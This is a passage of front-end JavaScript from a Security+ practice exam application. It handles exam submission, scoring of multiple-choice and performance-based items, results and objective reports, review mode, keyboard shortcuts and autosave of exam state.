  const answered=S.questions.filter(q=>isAnswered(q.id)).length;
  const incomplete=total-answered;
  $('m-answered').textContent=answered;
  $('m-unanswered').textContent=incomplete;
  $('m-flagged').textContent=S.flags.size;
  const warn=$('m-warn-line');
  if(warn)warn.textContent=incomplete>0
    ?`You still have ${incomplete} incomplete item${incomplete===1?'':'s'}. Ending the exam submits them unanswered.`
    :'Once you end the exam, you cannot return to any question.';
  openModal('modal-end');
}

function submitExam() {
  closeExamSheet();
  closeModal('modal-end');
  closeModal('modal-time-warn');
  closeModal('modal-exit');
  closeModal('modal-resume');
  if (S.timerHandle) clearInterval(S.timerHandle);
  S.endTime = Date.now();
  // Record time for current question
  recordQuestionTime(S.questions[S.currentIdx]?.id);
  seedPBQDefaults();
  S.reviewMode = true;
  document.getElementById('exam-screen').setAttribute('data-ephase','item');
  stopSnapshotAutosave();
  discardExamSnapshot();

  if (S.mode === 'study') {
    showStudySummary();
  } else {
    computeAndShowResults();
  }
}

function computeScore(q) {
  const ans=S.answers[q.id];
  if(!isAnswered(q.id)) return 0;

  switch(q.type){
    case 'mcq-single': {
      const correct=q.options?.find(o=>o.correct);
      return correct&&ans===correct.id?1:0;
    }
    case 'mcq-multi': {
      const correctIds=(q.options||[]).filter(o=>o.correct).map(o=>o.id);
      const given=Array.isArray(ans)?ans:[];
      let pts=0;
      given.forEach(id=>{if(correctIds.includes(id))pts++;else pts--;});
      return Math.max(0,pts)/correctIds.length;
    }
    case 'pbq-firewall': {
      const rules=q.rules.filter(r=>!r.locked);
      if(!rules.length)return 1;
      return rules.filter(r=>ans[r.id]===r.correct).length/rules.length;
    }
    case 'pbq-log': {
      let pts=0;
      if(ans.attackType===q.correctAttack)pts++;
      if(ans.attackerIP===q.attackerIP)pts++;
      if(ans.remediation===q.correctRemediation)pts++;
      if(ans.affectedAsset===q.correctAsset)pts++;
      return pts/4;
    }
    case 'pbq-sequence': {
      const valid=q.items.filter(i=>!i.invalid);
      if(!valid.length) return 1;
      const order=Array.isArray(ans)?ans:(Array.isArray(ans?.order)?ans.order:[]);
      const expected=[...valid].sort((a,b)=>(a.correctPosition??0)-(b.correctPosition??0)).map(i=>i.id);
      let correct=0;
      expected.forEach((id,idx)=>{ if(order[idx]===id) correct++; });
      const actualInvalid=(q.items.find(i=>i.invalid)||{}).id;
      const invalidOk=ans && (ans.invalidId ? ans.invalidId===actualInvalid : ans.invalidPlaced===true);
      return Math.max(0, correct + (invalidOk?1:0)) / (expected.length + 1);
    }
    case 'pbq-placement': {
      const total=q.items.length;
      let correct=0;
      q.items.forEach(item=>{
        const zoneAns=ans[item.correct]||[];
        if(zoneAns.includes(item.id))correct++;
      });
      return correct/total;
    }
    case 'pbq-compliance': {
      return q.pairs.filter(p=>ans[p.id]===p.correct).length/q.pairs.length;
    }
    case 'pbq-vulnscan': {
      let pts=0,total=0;
      // Priority queue scoring
      q.correctPriority.forEach((fid,idx)=>{total++;if((ans.priorityQueue||[])[idx]===fid)pts++;});
      // Remediation scoring
      const nonPriority=q.findings.filter(f=>!q.correctPriority.includes(f.id));
      nonPriority.forEach(f=>{total++;if((ans.remediations||{})[f.id]===f.correctAction)pts++;});
      return total?pts/total:0;
    }
    case 'pbq-crypto': {
      return q.nodes.filter(n=>ans[n.id]===n.correct).length/q.nodes.length;
    }
    case 'pbq-terminal':
    case 'pbq-packet': {
      const tasks=q.tasks||[];
      if(!tasks.length) return 1;
      return tasks.filter(t=>ans[t.id]===t.correct).length/tasks.length;
    }
    default: return 0;
  }
}

function calcScaledScore(rawPct) {
  if(rawPct<70)return Math.round(100+(rawPct/70)*650);
  return Math.round(750+((rawPct-70)/30)*150);
}

function setResultRing(p,passed,ofText,markDeg,kicker){
  const ring=$('r-ring'),rs=$('results-screen');
  if(rs)rs.dataset.outcome=passed?'pass':'fail';
  if($('r-of'))$('r-of').textContent=ofText;
  if($('r-kicker'))$('r-kicker').textContent=kicker;
  if(!ring)return;
  ring.style.setProperty('--mark',markDeg+'deg');
  ring.style.setProperty('--p',0);
  requestAnimationFrame(()=>requestAnimationFrame(()=>ring.style.setProperty('--p',Math.round(p*10)/10)));
}

// Official SY0-701 objective titles (CompTIA exam objectives v5.0).
const OBJ701={
 "1.1":"Compare and contrast various types of security controls",
 "1.2":"Summarize fundamental security concepts",
 "1.3":"Explain the importance of change management processes and the impact to security",
 "1.4":"Explain the importance of using appropriate cryptographic solutions",
 "2.1":"Compare and contrast common threat actors and motivations",
 "2.2":"Explain common threat vectors and attack surfaces",
 "2.3":"Explain various types of vulnerabilities",
 "2.4":"Given a scenario, analyze indicators of malicious activity",
 "2.5":"Explain the purpose of mitigation techniques used to secure the enterprise",
 "3.1":"Compare and contrast security implications of different architecture models",
 "3.2":"Given a scenario, apply security principles to secure enterprise infrastructure",
 "3.3":"Compare and contrast concepts and strategies to protect data",
 "3.4":"Explain the importance of resilience and recovery in security architecture",
 "4.1":"Given a scenario, apply common security techniques to computing resources",
 "4.2":"Explain the security implications of proper hardware, software, and data asset management",
 "4.3":"Explain various activities associated with vulnerability management",
 "4.4":"Explain security alerting and monitoring concepts and tools",
 "4.5":"Given a scenario, modify enterprise capabilities to enhance security",
 "4.6":"Given a scenario, implement and maintain identity and access management",
 "4.7":"Explain the importance of automation and orchestration related to secure operations",
 "4.8":"Explain appropriate incident response activities",
 "4.9":"Given a scenario, use data sources to support an investigation",
 "5.1":"Summarize elements of effective security governance",
 "5.2":"Explain elements of the risk management process",
 "5.3":"Explain the processes associated with third-party risk assessment and management",
 "5.4":"Summarize elements of effective security compliance",
 "5.5":"Explain types and purposes of audits and assessments",
 "5.6":"Given a scenario, implement security awareness practices"
};
function objTitle(o,track){ return ((track||S.examTrack)==='801'?SY801_OBJECTIVES:OBJ701)[o]||''; }
const _objSort=(a,b)=>{const [x1,y1]=a.split('.').map(Number),[x2,y2]=b.split('.').map(Number);return x1-x2||y1-y2;};
// Score-report pieces shared by exam and study results.
function _resultStats(){
  const qs=S.questions;
  const correct=qs.filter(q=>computeScore(q)>=0.999).length;
  const skipped=qs.filter(q=>!isAnswered(q.id)).length;
  const partial=qs.filter(q=>{const sc=computeScore(q);return sc>0&&sc<0.999;}).length;
  const wrong=qs.length-correct-partial-skipped;
  const used=S.startTime?Math.max(0,Math.floor(((S.endTime||Date.now())-S.startTime-(S.pausedMs||0))/1000)):0;
  const hints=qs.filter(q=>S.hintUsed&&S.hintUsed.has(q.id)).length;
  $('r-stats').innerHTML=`
    <div class="r-stat" data-k="correct"><div class="r-stat-n green">${correct}</div><div class="r-stat-l">Correct</div></div>
    <div class="r-stat" data-k="wrong"><div class="r-stat-n red">${wrong}</div><div class="r-stat-l">Incorrect</div></div>
    ${partial?`<div class="r-stat" data-k="partial"><div class="r-stat-n amber">${partial}</div><div class="r-stat-l">Partial credit</div></div>`:''}
    <div class="r-stat" data-k="skipped"><div class="r-stat-n">${skipped}</div><div class="r-stat-l">Unanswered</div></div>
    <div class="r-stat" data-k="time"><div class="r-stat-n">${fmtClock(used)}</div><div class="r-stat-l">Time used${S.timeLimit?` of ${Math.round(S.timeLimit/60)}m`:''}</div></div>`;
  return {correct,partial,wrong,skipped,used,hints};
}
function _resultContext(st){
  const bits=[];
  if(S.mode==='exam')bits.push(S.timing==='pressure'?'Pressure timing':'Standard timing');
  if(st.hints)bits.push(`${st.hints} hint${st.hints===1?'':'s'} used`);
  if(S.flags&&S.flags.size)bits.push(`${S.flags.size} flagged`);
  return bits.join(' · ');
}
function renderObjectiveReport(){
  const by={};
  S.questions.forEach(q=>{ if(!q.obj)return; const o=by[q.obj]||(by[q.obj]={n:0,miss:0});
    o.n++; if(computeScore(q)<0.999)o.miss++; });
  const missed=Object.keys(by).filter(o=>by[o].miss).sort(_objSort);
  S.lastMissedObjs=missed;
  const el=$('r-objs'); if(!el)return;
  if(!missed.length){ el.innerHTML='<p class="obj-none">No objectives missed. Every item answered correctly.</p>'; return; }
  el.innerHTML=`<ol class="obj-list">${missed.map(o=>`<li>
      <span class="obj-n">${esc(o)}</span>
      <span class="obj-t">${esc(objTitle(o)||domLabel(o.split('.')[0]+'.0'))}</span>
      <span class="obj-m">${by[o].miss}<small>/${by[o].n}</small></span></li>`).join('')}</ol>
    <div class="obj-actions">
      <button class="btn-result ghost" data-on-click="retestIds(missedLastTime())">Retest the missed questions</button>
      ${S.examTrack==='801'?'':`<button class="btn-result ghost" data-on-click="launchWeakSpot()">Drill these objectives</button>`}
    </div>`;
}
function _renderPbqCard(pbqResults){
  const card=document.querySelector('.pbq-breakdown-card'), pbqEl=$('r-pbqs');
  if(card)card.hidden=!pbqResults.length;
  if(!pbqResults.length){pbqEl.innerHTML='';return;}
  pbqEl.innerHTML=pbqResults.map(({q,score})=>`
      <div class="pbq-result-row">
        <span class="pbq-type-label">${esc(q.title||q.type)}</span>
        <div class="pbq-score-chips">${Array.from({length:5},(_,i)=>`<div class="pbq-score-chip ${i<Math.round(score*5)?'on':'off'}"></div>`).join('')}</div>
        <span class="pbq-pct ${score>=0.7?'pass':'fail'}">${Math.round(score*100)}%</span>
      </div>`).join('');
}

function computeAndShowResults() {
  recordAttempt('exam');
  const domainScores={};
  Object.keys(S.examTrack==='801'?SY801_DOMAINS:DOMAINS).forEach(d=>domainScores[d]={pts:0,max:0,pbqs:0,pbqPts:0});

  let totalPts=0,maxPts=0;
  const pbqResults=[];

  S.questions.forEach(q=>{
    const isPBQ=q.type?.startsWith('pbq');
    const weight=isPBQ?2:1;
    const score=computeScore(q);
    const pts=score*weight;
    totalPts+=pts;maxPts+=weight;

    const d=q.domain;
    if(domainScores[d]){
      domainScores[d].pts+=pts;domainScores[d].max+=weight;
      if(isPBQ){domainScores[d].pbqs++;domainScores[d].pbqPts+=score;}
    }
    if(isPBQ)pbqResults.push({q,score});
  });

  // Track for weak domain filter
  window._domainScores=domainScores;

  const rawPct=maxPts?Math.round(totalPts/maxPts*100):0;
  const scaled=calcScaledScore(rawPct);
  const passed=scaled>=750;
  const timeUsed=S.startTime?Math.floor((S.endTime-S.startTime-(S.pausedMs||0))/1000):0;

  // Results UI
  const scoreEl=$('r-score');scoreEl.textContent=scaled;scoreEl.className=`score-val ${passed?'pass':'fail'}`;
  const pfEl=$('r-pf');pfEl.textContent=passed?'Pass':'Fail';pfEl.className=`pass-fail-badge ${passed?'pass':'fail'}`;
  $('r-raw').textContent=`Raw ${rawPct}% · PBQs count double`;
  $('r-headline').textContent=passed?'Pass':'Below the pass mark';
  const track=S.examTrack==='801'?'SY0-801 (V8) Experimental Preview':'SY0-701 CompTIA Security+';
  $('r-domains-h').textContent='Performance by domain';$('r-pbqs-h').textContent='Performance-based questions';
  $('r-retake-lbl').textContent='Retake this form';
  document.getElementById('results-screen').dataset.kind='exam';
  setResultRing(Math.max(0,Math.min(100,(scaled-100)/8)),passed,'of 900',(750-100)/800*360,(S.sessionLabel||'Exam')+' · complete');
  const st=_resultStats();
  $('r-sub').textContent=`${track}${_resultContext(st)?' · '+_resultContext(st):''}`;

  // Domain breakdown
  const domEl=$('r-domains');domEl.innerHTML='';
  Object.entries(domainScores).forEach(([d,s])=>{
    if(!s.max)return;
    const pct=Math.round(s.pts/s.max*100);
    domEl.innerHTML+=`
      <div class="db-row">
        <div class="db-row-header">
          <span>${esc(domLabel(d))}</span>
          <span class="db-pct ${pct>=70?'pass':pct>=50?'amber':'fail'}">${pct}%</span>
        </div>
        <div class="db-bar-bg">
          <div class="db-bar-fill ${pct>=70?'pass':pct>=50?'amber':'fail'}" style="width:${pct}%"></div>
          <div class="db-threshold-line" title="70% guide line"></div>
        </div>
      </div>`;
  });
  renderObjectiveReport();
  _renderPbqCard(pbqResults);

    saveSessionResult(Math.round((S.questions.reduce((t,q)=>t+(computeScore(q)*(q.type?.startsWith('pbq')?2:1)),0)/S.questions.reduce((t,q)=>t+(q.type?.startsWith('pbq')?2:1),0))*100)||0, S.questions.reduce((t,q)=>t+(computeScore(q)*(q.type?.startsWith('pbq')?2:1)),0)/S.questions.reduce((t,q)=>t+(q.type?.startsWith('pbq')?2:1),0)>=0.7, S.mode);
  showScreen('results-screen');
}

// ============================================================
// REVIEW MODE
// ============================================================
// ============================================================
// REVIEW MODE (post-exam) — lives inside #exam-screen
// ============================================================
function reviewMetrics(){
  let correct=0,partial=0,incorrect=0,incomplete=0,pts=0,max=0;
  (S.questions||[]).forEach(q=>{
    const w=String(q.type||'').startsWith('pbq')?2:1;
    const sc=computeScore(q);
    pts+=sc*w; max+=w;
    if(!isAnswered(q.id)) incomplete++;
    else if(sc>=0.999) correct++;
    else if(sc>0) partial++;
    else incorrect++;
  });
  const raw=max?Math.round(pts/max*100):0;
  return {correct,partial,incorrect,incomplete,total:(S.questions||[]).length,raw,scaled:calcScaledScore(raw),flagged:S.flags.size};
}

function updateScorePill(){
  const pill=$('tb-score-pill');
  if(!pill)return;
  if(!S.reviewMode){pill.innerHTML='';return;}
  const m=reviewMetrics();
  pill.innerHTML=`${m.scaled} <span style="color:var(--text-dim);font-weight:600">/ 900</span> <span class="pf ${m.scaled>=750?'pass':'fail'}">${m.scaled>=750?'PASS':'FAIL'}</span>`;
}

function showReview(filter){
  if(!S.questions||!S.questions.length){go('#/');route();return;}
  S.reviewMode=true;S.reviewPhase=false;
  S.revFilter=filter||'all';
  if(S.timerHandle){clearInterval(S.timerHandle);S.timerHandle=null;}
  if(S.pauseStart!==null){S.pausedMs+=(Date.now()-S.pauseStart);S.pauseStart=null;}
  document.querySelectorAll('.modal-overlay.open').forEach(m=>m.classList.remove('open'));
  const po=$('pause-overlay');if(po)po.classList.remove('open');
  const ex=$('exam-screen');
  ex.setAttribute('data-review-mode','true');
  ex.setAttribute('data-ephase','review');
  const chip=$('x-mode-chip');if(chip)chip.textContent=S.examTrack==='801'?'SY0-801 · Review':'Review';
  const lbl=$('tb-review-label');if(lbl)lbl.textContent='Grid';
  buildNavigator();
  renderExamReview(S.revFilter);
  showScreen('exam-screen');
  updateScorePill();
}

function reviewOrGrid(){
  if(S.reviewMode) backToReviewGrid();
  else openExamReview();
}

function backToReviewGrid(){
  if(!S.reviewMode) return;
  S.reviewPhase=false;
  const ex=$('exam-screen');
  ex.setAttribute('data-ephase','review');
  renderExamReview(S.revFilter||'all');
  updateScorePill();
}

function backToDashboardFromReview(){
  exitReviewMode();
  go('#/');
  route();
}

function retakeExam(){
  const cfg=S.lastCfg||{mode:S.mode,variant:S.examVariant,label:S.sessionLabel,track:S.examTrack,tag:S.sy801Tag,
    timeLimit:S.timeLimit,count:S.studyCount,launchOpts:S.launchOpts,explain:S.showExplanations};
  exitReviewMode();
  launchSession(JSON.parse(JSON.stringify(cfg)));
}

function newExamFromReview(){
  if(S.examTrack==='801'){
    const next=(((S.examVariant||1))%3)+1;
    exitReviewMode();
    launchSY801({mode:'exam',variant:next,label:'SY0-801 Preview '+next});
    return;
  }
  const n=EXAM_VARIANTS.length;
  const next=(((S.examVariant||1))%n)+1;
  exitReviewMode();
  launchSession({mode:'exam',variant:next,label:EXAM_VARIANTS[next-1].label});
}

function openReviewItem(idx){
  if(idx<0||idx>=S.questions.length)return;
  S._scrollTop=true;
  S.currentIdx=idx;
  S.reviewPhase=false;
  const ex=$('exam-screen');
  ex.setAttribute('data-ephase','item');
  if(S.reviewMode)ex.setAttribute('data-review-mode','true');
  renderQ();
  updateScorePill();
}

function goToExamQ(idx){ openReviewItem(idx); }
function applyReviewFilter(btn, filter){ S.revFilter=filter; renderExamReview(filter); }
function buildReview(){ renderExamReview(S.revFilter||'all'); }

function _reviewMatches(q,f){
  const sc=computeScore(q);
  if(f==='flagged') return S.flags.has(q.id);
  if(f==='pbq') return String(q.type||'').startsWith('pbq');
  if(f==='correct') return isAnswered(q.id)&&sc>=0.999;
  if(f==='incorrect'||f==='missed') return !isAnswered(q.id)||sc<0.999;
  if(f==='incomplete') return !isAnswered(q.id);
  return true;
}

function renderExamReview(f){
  const host=$('exam-review-phase');
  if(!host)return;
  f=f||S.revFilter||'all';
  S.revFilter=f;
  const post=!!S.reviewMode;
  const m=reviewMetrics();
  const filters=post
    ? [['all','All'],['missed','Incorrect & Incomplete'],['flagged','Flagged'],['pbq','PBQs'],['correct','Correct']]
    : [['all','Review All'],['incomplete','Review Incomplete'],['flagged','Review Flagged']];

  const items=[];
  S.questions.forEach((q,i)=>{
    if(!_reviewMatches(q,f))return;
    const sc=post?computeScore(q):0;
    const pbq=String(q.type||'').startsWith('pbq');
    let cls='incomplete', st='Incomplete';
    if(isAnswered(q.id)&&!post){cls='answered';st='Answered';}
    else if(isAnswered(q.id)){
      if(sc>=0.999){cls='correct';st='Correct';}
      else if(sc>0){cls='partial';st=Math.round(sc*100)+'%';}
      else {cls='incorrect';st='Incorrect';}
    }
    const flagged=S.flags.has(q.id);
    items.push(`<button class="xrev-item ${cls}${flagged?' flagged':''}" data-idx="${i}" data-on-click="jumpFromReview(${i})">
      <span class="fl"${flagged?' style="color:var(--warning)"':''}><svg class="ico"><use href="#${flagged?'i-flag':'i-exam'}"/></svg></span>
      <span class="qn">Q${i+1}</span>
      ${pbq?'<span class="mini-tag pbq">PBQ</span>':''}
      <span class="st">${st}</span>
    </button>`);
  });

  const chips=filters.map(([k,label])=>{
    const n=k==='flagged'?S.flags.size:(k==='all'?S.questions.length:S.questions.filter(q=>_reviewMatches(q,k)).length);
    return `<button class="xrev-chip${f===k?' active':''}" data-rfilter="${k}" data-on-click="renderExamReview('${k}')">${label} <span style="opacity:.7">${n}</span></button>`;
  }).join('');

  const metricsHtml=post?`
    <div class="xrev-metrics">
      <div class="xrev-metric ${m.scaled>=750?'pass':'fail'}"><div class="k">Scaled score</div><div class="v">${m.scaled} <span style="font-size:11px;color:var(--text-dim)">/ 900</span></div></div>
      <div class="xrev-metric pass"><div class="k">Correct</div><div class="v">${m.correct}</div></div>
      <div class="xrev-metric amber"><div class="k">Partial</div><div class="v">${m.partial}</div></div>
      <div class="xrev-metric fail"><div class="k">Incorrect</div><div class="v">${m.incorrect}</div></div>
      <div class="xrev-metric"><div class="k">Incomplete</div><div class="v">${m.incomplete}</div></div>
      <div class="xrev-metric amber"><div class="k">Flagged</div><div class="v">${m.flagged}</div></div>
    </div>
    <div class="xrev-note">Read-only review. Correct answers are shown in green, your selections in red when wrong. PBQ items show the model solution beneath the scenario.</div>`:`
    <div class="xrev-desc">Review any item before ending the exam. Unanswered items are marked incomplete. Flagging an item does not change its score.</div>
    <div class="xrev-status">
      <div>Items <span class="xrev-inc" id="x-inc-note">(${m.incomplete} Unseen/Incomplete)</span></div>
      <div class="xrev-flags" id="x-flags-note">${m.flagged} flagged</div>
    </div>`;

  const foot=post?`
    <div class="xrev-foot">
      <button class="xbtn" data-on-click="backToDashboardFromReview()"><svg class="ico"><use href="#i-home"/></svg>Back to Dashboard</button>
      <div class="spacer"></div>
      <button class="xbtn" data-on-click="showScreen('results-screen')"><svg class="ico"><use href="#i-analytics"/></svg>Score Breakdown</button>
      <button class="xbtn" style="border-color:var(--accent);color:var(--accent)" data-on-click="newExamFromReview()"><svg class="ico"><use href="#i-refresh"/></svg>New Exam</button>
    </div>`:`
    <div class="xrev-foot">
      <button class="xbtn" data-on-click="closeExamReview()">End Review</button>
      <div class="spacer"></div>
      <div class="xrev-filters" style="padding:0;border:none;background:transparent">${chips}</div>
      <button class="xbtn" style="border-color:var(--danger);color:var(--danger)" data-on-click="triggerEndExam()">End Exam</button>
    </div>`;

  host.innerHTML=`
    <div class="xreview-card">
      <div class="xrev-head" style="display:flex;align-items:center;gap:10px">
        <h1>${post?'Post-Exam Review':'Item Review'}</h1>
        <span class="xrev-flags" style="margin-left:auto">${post?esc(S.sessionLabel||'Exam'):''}</span>
      </div>
      ${metricsHtml}
      ${post?`<div class="xrev-filters">${chips}</div>`:''}
      <div class="xrev-grid">${items.length?items.join(''):'<div class="xrev-empty">No items match this filter.</div>'}</div>
      ${foot}
    </div>`;
}

function jumpFromReview(idx){
  if(idx<0||idx>=S.questions.length)return;
  if(S.reviewMode){ openReviewItem(idx); return; }
  S.reviewPhase=false;
  $('exam-screen').setAttribute('data-ephase','item');
  goTo(idx);
}

function saveSessionResult(score,passed,mode){try{const h=JSON.parse(localStorage.getItem('sy0701_history')||'[]');h.unshift({date:new Date().toLocaleDateString(),time:new Date().toLocaleTimeString(),score,passed,mode});localStorage.setItem('sy0701_history',JSON.stringify(h.slice(0,5)));}catch(e){}}
function restartExam(){
  if(S.timerHandle){clearInterval(S.timerHandle);S.timerHandle=null;}
  S.questions=[];S.answers={};S.flags=new Set();S.endTime=null;S.reviewMode=false;
  const ex=$('exam-screen');if(ex){ex.removeAttribute('data-review-mode');ex.setAttribute('data-ephase','item');}
  go('#/');route();
}

// ============================================================
// KEYBOARD SHORTCUTS
// ============================================================
document.addEventListener('keydown',e=>{
  const active=document.querySelector('.screen.active');
  if(!active||active.id!=='exam-screen')return;
  if(S.pauseStart!==null){
    const sl=$('settings-layer');
    if((e.key==='p'||e.key==='P')&&!e.altKey&&!e.ctrlKey&&!e.metaKey&&!(sl&&sl.classList.contains('open'))){e.preventDefault();resumeExam();}
    return;
  }
  if(examSheetOpen()){ if(e.key==='Escape'){e.preventDefault();closeExamSheet();} return; }
  if((e.key==='m'||e.key==='M')&&!e.altKey&&!e.ctrlKey&&!e.metaKey&&!['INPUT','TEXTAREA','SELECT'].includes((e.target&&e.target.tagName)||'')){e.preventDefault();openExamSheet();return;}
  if(e.key==='?'&&!['INPUT','TEXTAREA','SELECT'].includes((e.target&&e.target.tagName)||'')){e.preventDefault();openKeys();return;}
  if(document.querySelector('.modal-overlay.open')){
    if(e.key==='Escape') document.querySelectorAll('.modal-overlay.open').forEach(m=>m.classList.remove('open'));
    return;
  }
  if(S.reviewMode){
    const typing=['INPUT','TEXTAREA','SELECT'].includes((e.target&&e.target.tagName)||'');
    if(typing)return;
    if(e.key==='ArrowRight'){e.preventDefault();reviewNext();return;}
    if(e.key==='ArrowLeft'){e.preventDefault();reviewPrev();return;}
    if(e.key==='Escape'||e.key==='g'||e.key==='G'){e.preventDefault();backToReviewGrid();return;}
    return;
  }
  if(S.reviewPhase)return;
  const q=S.questions[S.currentIdx];
  if(!q)return;

  if(e.altKey){
    if(e.key==='f'||e.key==='F'){e.preventDefault();toggleFlag();}
    if(e.key==='n'||e.key==='N'){e.preventDefault();nextQ();}
    if(e.key==='p'||e.key==='P'){e.preventDefault();prevQ();}
  }
  if(e.ctrlKey){
    if(e.key==='End'){e.preventDefault();goTo(S.questions.length-1);}
    if(e.key==='Home'){e.preventDefault();goTo(0);}
  }
  if(e.key==='Escape') document.querySelectorAll('.modal-overlay.open').forEach(m=>m.classList.remove('open'));

  if(!e.altKey&&!e.ctrlKey&&!e.metaKey){
    const typing=['INPUT','TEXTAREA','SELECT'].includes((e.target&&e.target.tagName)||'');
    if(typing)return;
    if(e.key==='ArrowRight'){e.preventDefault();nextClick();return;}
    if(e.key==='ArrowLeft'){e.preventDefault();prevClick();return;}
    if(e.key==='Enter'&&document.getElementById('continue-btn')&&!(e.target&&e.target.closest&&e.target.closest('.opt-row,button'))){e.preventDefault();continueStudy();return;}
    if(e.key===']'){e.preventDefault();nextClick();return;}
    if(e.key==='['){e.preventDefault();prevClick();return;}
    if(e.key==='f'||e.key==='F'){e.preventDefault();toggleFlag();return;}
    if(e.key==='p'||e.key==='P'){e.preventDefault();togglePause();return;}
    if((e.key==='h'||e.key==='H')&&highlightSelection()){e.preventDefault();return;}
    if(e.shiftKey&&(q.type==='mcq-single'||q.type==='mcq-multi')&&/^[A-Ea-e]$/.test(e.key)){
      const L=e.key.toUpperCase(); if(q.options&&q.options.some(o=>o.id===L)){e.preventDefault();toggleStrike(q.id,L);renderQ();}
      return;
    }
    const key=e.key.toUpperCase();
    let letter=['A','B','C','D','E'].includes(key)?key:null;
    if(!letter&&/^[1-9]$/.test(key)&&(q.type==='mcq-single'||q.type==='mcq-multi')){
      letter=(q.options?.[parseInt(key)-1]||{}).id||null;
    }
    if(letter&&(q.type==='mcq-single'||q.type==='mcq-multi')){
      const opt=q.options?.find(o=>o.id===letter);if(!opt)return;
      if(q.type==='mcq-single'){S.answers[q.id]=letter;maybeAutoAdvance(q);renderQ();}
      else{
        const cur=Array.isArray(S.answers[q.id])?[...S.answers[q.id]]:[];
        const idx=cur.indexOf(letter);
        if(idx>=0)cur.splice(idx,1);
        else if(cur.length<(q.selectCount||2))cur.push(letter);
        S.answers[q.id]=cur;maybeAutoAdvance(q);renderQ();
      }
    }
  }
});

// ============================================================
// EXAM PANEL TOGGLES (hide/show, persisted)
// ============================================================
let _panels = Object.assign({left:true,right:true,drawer:false}, (()=>{try{return JSON.parse(localStorage.getItem('sy0701_panels')||'null')||{};}catch(e){return{};}})());
function _savePanels(){try{localStorage.setItem('sy0701_panels',JSON.stringify({drawer:!!_panels.drawer}));}catch(e){}}
function drawerIsOpen(){return document.body.dataset.drawer==='open';}
function toggleDrawer(){
  document.body.dataset.drawer = drawerIsOpen() ? 'closed' : 'open';
  _panels.drawer = drawerIsOpen();
  _savePanels();
}
function syncDrawer(){
  document.body.dataset.drawer = _panels.drawer ? 'open' : 'closed';
}
function toggleRpanel(){ toggleDrawer(); }
function toggleSidebar(){ toggleDrawer(); }

// Sync toggles on load
document.addEventListener('DOMContentLoaded', () => {
  syncDrawer();
});

// ============================================================
// SNAPSHOT AUTOSAVE / RESUME (crash-safe exam state)
// ============================================================
const SNAP_KEY='sy0701_exam_snapshot';
let _snapHandle=null;
function isExamLive(){
  return !!(S.questions.length && !S.endTime && $('exam-screen').classList.contains('active'));
}
function saveExamSnapshot(){
  if(!isExamLive())return;
  try{
    _saveJson(SNAP_KEY,{v:1,mode:S.mode,questions:S.questions,idx:S.currentIdx,answers:S.answers,
      flags:[...S.flags],timeRemaining:S.timeRemaining,elapsedMs:Math.max(0,Date.now()-(S.startTime||Date.now())-(S.pausedMs||0)-(S.pauseStart!==null?Date.now()-S.pauseStart:0)),
      times:Object.assign({},_questionTimings),studyCount:S.studyCount,launchOpts:S.launchOpts,
      examFocus:S.examFocus,showExplanations:S.showExplanations,timeLimit:S.timeLimit||null,
      examVariant:S.examVariant||1,sessionLabel:S.sessionLabel||null,
      examTrack:S.examTrack||'701',sy801Tag:S.sy801Tag||null,lastCfg:S.lastCfg||null,
      struck:S.struck||{},hl:S.hl||{},hints:[...(S.hintUsed||[])],hintPick:S.hintPick||{},timing:S.timing||'standard',
      savedAt:Date.now()});
  }catch(e){}
}
function hasExamSnapshot(){try{return !!JSON.parse(localStorage.getItem(SNAP_KEY)||'null');}catch(e){return false;}}
function discardExamSnapshot(){try{localStorage.removeItem(SNAP_KEY);}catch(e){}}
function startSnapshotAutosave(){
  if(_snapHandle)clearInterval(_snapHandle);
  _snapHandle=setInterval(()=>{if(isExamLive())saveExamSnapshot();},5000);
}
function stopSnapshotAutosave(){if(_snapHandle){clearInterval(_snapHandle);_snapHandle=null;}}
function abandonLiveExam(){
  stopSnapshotAutosave();
  if(S.timerHandle){clearInterval(S.timerHandle);S.timerHandle=null;}
}
function resumeExamFromSnapshot(){
  const d=_loadJson(SNAP_KEY,null);
  if(!d||!Array.isArray(d.questions)||!d.questions.length)return false;
  abandonLiveExam();
  Object.keys(_questionTimings).forEach(k=>delete _questionTimings[k]);
  Object.assign(_questionTimings,d.times||{});
  S.mode=d.mode||'study';S.questions=d.questions;
  S.currentIdx=Math.min(d.idx||0,d.questions.length-1);
  S.answers=d.answers||{};S.flags=new Set(d.flags||[]);
  S.timeRemaining=d.timeRemaining||0;S.timeLimit=d.timeLimit||null;
  S.startTime=Date.now()-(d.elapsedMs||0);S.endTime=null;
  S.studyCount=d.studyCount||20;S.launchOpts=d.launchOpts||null;S.examFocus=d.examFocus||null;
  S.examVariant=d.examVariant||1;S.sessionLabel=d.sessionLabel||null;
  S.examTrack=d.examTrack==='801'?'801':'701';S.sy801Tag=d.sy801Tag||null;S.lastCfg=d.lastCfg||null;
  S.showExplanations=!!d.showExplanations;
  S.reviewMode=false;S.reviewPhase=false;S.reviewFilter='all';S.timeWarnShown=false;
  S.hintUsed=new Set(Array.isArray(d.hints)?d.hints:[]);S.hintPick=d.hintPick||{};
  S.struck=d.struck&&typeof d.struck==='object'?d.struck:{};S.hl=d.hl&&typeof d.hl==='object'?d.hl:{};
  S.timing=d.timing==='pressure'?'pressure':'standard';
  S.pausedMs=0;S.pauseStart=null;
  $('paused-badge').classList.add('hidden');
  _syncTrackChrome();
  $('x-prev').disabled=S.currentIdx===0;
  document.getElementById('exam-screen').setAttribute('data-ephase','item');
  document.getElementById('exam-screen').removeAttribute('data-review-mode');
  const _pill2=$('tb-score-pill'); if(_pill2)_pill2.innerHTML='';
  const _rl2=$('tb-review-label'); if(_rl2)_rl2.textContent='Review';
  buildNavigator();
  showScreen('exam-screen');
  renderQ();
  startTimer();
  startSnapshotAutosave();
  return true;
}
function fmtClock(sec){
  if(!sec||sec<0)sec=0;
  sec=Math.round(sec);
  const m=Math.floor(sec/60),s=sec%60,h=Math.floor(m/60);
  return h?`${h}:${String(m%60).padStart(2,'0')}:${String(s).padStart(2,'0')}`:`${m}:${String(s).padStart(2,'0')}`;
}

// ============================================================
// ITEM PHASE NAV + AUTO-ADVANCE (Pearson-style)
// ============================================================
function maybeAutoAdvance(q){
  if(!q||S.reviewMode||S.reviewPhase)return;
  if(PREFS.autoAdvance!==true)return;
  if(S.showExplanations)return;
  if(S.pauseStart!==null)return;
  const a=S.answers[q.id];
  if(!a)return;
  if(q.type==='mcq-single'||(q.type==='mcq-multi'&&Array.isArray(a)&&a.length>=(q.selectCount||2))){
    setTimeout(()=>{
